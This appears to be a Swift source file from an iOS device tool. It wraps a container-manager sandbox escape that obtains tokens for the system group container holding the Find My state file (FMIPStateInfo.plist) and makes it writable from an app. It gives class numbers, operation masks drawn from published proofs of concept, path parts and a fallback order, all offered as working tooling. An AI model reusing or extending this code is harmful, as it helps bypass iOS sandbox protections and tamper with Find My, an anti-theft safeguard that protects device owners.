// ============================================================
// iDevicePro TEAM
// DEVELOPER: SHERZOD99
// ============================================================

import Foundation

/// Reaches the Find My state file through the container manager.
///
/// ## Why this and not a tunnel
///
/// The file lives in a **system group container**:
///
///     /private/var/containers/Shared/SystemGroup/
///         systemgroup.com.apple.icloud.findmydevice.managed/
///         Library/Preferences/FMIPStateInfo.plist
///
/// The app's own sandbox cannot see that path, and reaching it over a tunnel
/// needs a pairing record, a VPN and a running device gateway - three things
/// that can each be missing, and all three of which the tool this is modelled on
/// does without.
///
/// `libsystem_containermanager.dylib` is the library the system itself uses to
/// resolve a container path, and it is loadable from inside an app.  Asking it
/// for the container by **class** and **identifier** returns the path and a
/// sandbox token; consuming the token extends the app's sandbox to that
/// directory, after which ordinary `FileManager` calls work on it.
///
/// That is the whole mechanism: no tunnel, no pairing, no VPN, no device
/// gateway.
enum ContainerAccess {

    // MARK: - MCM classes

    /// The container classes `container_query_set_class` accepts.
    ///
    /// Measured from the tool this is modelled on, which tries them in this
    /// order and keeps the first that resolves:
    ///
    ///   * `13` - system group.  This is the one the Find My state file lives in.
    ///   * `12` - the geod system group, used as a fallback because it is a
    ///     system group the app can usually reach.
    ///   * `7`  - the app's own data container, the only one that needs no
    ///     token at all.
    enum ContainerClass: UInt64 {
        case appData = 7
        case systemGroupFallback = 12
        case systemGroup = 13

        /// Whether this class is named through the group setter or the plain one.
        ///
        /// Both setters take a single xpc string; they differ in which field of
        /// the query the string lands in.  A group container is named through
        /// `container_query_set_group_identifiers`, an app container through
        /// `container_query_set_identifiers`, and using the wrong one matches
        /// nothing - which reads exactly like "no such container".
        var isGroup: Bool {
            switch self {
            case .appData: return false
            case .systemGroupFallback, .systemGroup: return true
            }
        }

        /// The operation mask the query is asked for.
        ///
        /// Not optional: a query with no flags resolves no result at all, which
        /// reads exactly like "no such container".  The values are the ones the
        /// published PoCs state: `0x900000000` for a class-2 app-data container,
        /// `0x8100000000` for the class-13 system group and its class-12 geod
        /// fallback.  Using the class-2 mask for class 13 was the second reason
        /// the first build found nothing.
        var flags: UInt64 {
            switch self {
            case .appData: return 0x900000000
            case .systemGroupFallback, .systemGroup: return 0x8100000000
            }
        }

    }

    /// Which part of a container to resolve.
    ///
    /// Not optional: a query with no part resolves no result at all.  The two
    /// values that matter here are measured from the published class-13 PoC,
    /// which resolves the MobileGestalt cache with part 3 and gets
    /// `.../Library/Caches` back:
    ///
    ///   * `0` - the whole container root.
    ///   * `3` - `Library/Caches` inside it.
    ///
    /// The part decides the path the query answers with, and the sandbox
    /// extension is scoped to that path - so a part-3 extension does **not**
    /// grant `Library/Preferences`.  The Find My state file therefore needs
    /// part 0, and the MobileGestalt cache is asked for with part 3 first
    /// because that is the combination the PoC proves.
    enum ContainerPart: UInt64 {
        case whole = 0
        case caches = 3

        /// The path suffix this part adds to the container root.
        var suffix: String {
            switch self {
            case .whole: return ""
            case .caches: return "Library/Caches"
            }
        }
    }

    /// The container this tool needs.
    static let findMyGroup = "systemgroup.com.apple.icloud.findmydevice.managed"

    // MARK: - Errors

    enum AccessError: LocalizedError {
        case libraryUnavailable(String)
        case symbolMissing(String)
        case queryFailed(String)
        case noContainer(String)
        case tokenFailed(String)

        var errorDescription: String? {
            switch self {
            case .libraryUnavailable(let detail):
                return "The container manager could not be loaded: \(detail)"
            case .symbolMissing(let name):
                return "The container manager has no \(name)."
            case .queryFailed(let detail):
                return "The container query failed: \(detail)"
            case .noContainer(let identifier):
                return "No container was found for \(identifier)."
            case .tokenFailed(let detail):
                return "The container's sandbox token could not be consumed: \(detail)"
            }
        }
    }

    // MARK: - Result

    /// A resolved container: its path on disk, and whether the app may write it.
    struct Resolved {
        let path: String
        let containerClass: ContainerClass
        /// Which part of the container `path` points at.
        ///
        /// The extension is scoped to this path, so a caller that needs a
        /// sibling directory has to resolve again with the other part.
        let part: ContainerPart
        /// True when the sandbox extension was activated, i.e. the path is writable.
        let extended: Bool
        /// Which call activated the extension: `activate` or `consume`.
        ///
        /// Recorded because the two are different routes to the same permission
        /// and a failure report is only useful if it says which one was tried.
        let route: String
        /// The **owned** container object the extension belongs to.
        ///
        /// Freeing it is what revokes the extension, so the caller holds it
        /// until the work is done and then calls `release`.
        let handle: UnsafeMutableRawPointer?
    }

    // MARK: - Public API

    /// Resolve `identifier` and extend the sandbox to it.
    ///
    /// Tries the system-group class first, then the geod fallback, then the
    /// app's own container - the same order the reference uses, because a class
    /// that resolves on one iOS version may not on another and the first that
    /// answers is the one whose token is worth consuming.
    ///
    /// Every attempt's failure is collected, so the error the caller sees names
    /// what each class answered rather than only the last one.
    static func resolve(identifier: String = findMyGroup,
                        part: ContainerPart = .whole) throws -> Resolved {
        let mcm = try ContainerManager()

        var failures: [String] = []
        for containerClass in [ContainerClass.systemGroup,
                               ContainerClass.systemGroupFallback,
                               ContainerClass.appData] {
            do {
                return try mcm.resolve(identifier: identifier,
                                       containerClass: containerClass,
                                       part: part)
            } catch {
                failures.append("class \(containerClass.rawValue): \(error.localizedDescription)")
            }
        }
        throw AccessError.noContainer(identifier + " [" + failures.joined(separator: "; ") + "]")
    }

    /// Release a resolved container, revoking its sandbox extension.
    ///
    /// Called once the work is done.  `container_object_free` is what revokes
    /// the extension, so this is the call that closes the door again - the
    /// published PoC checks that the path is denied after it runs.
    static func release(_ resolved: Resolved) {
        guard resolved.handle != nil else { return }
        guard let mcm = try? ContainerManager() else { return }
        mcm.release(resolved)
    }
}

// ============================================================
// iDevicePro TEAM DEVELOPER (SHERZOD99)
// ============================================================
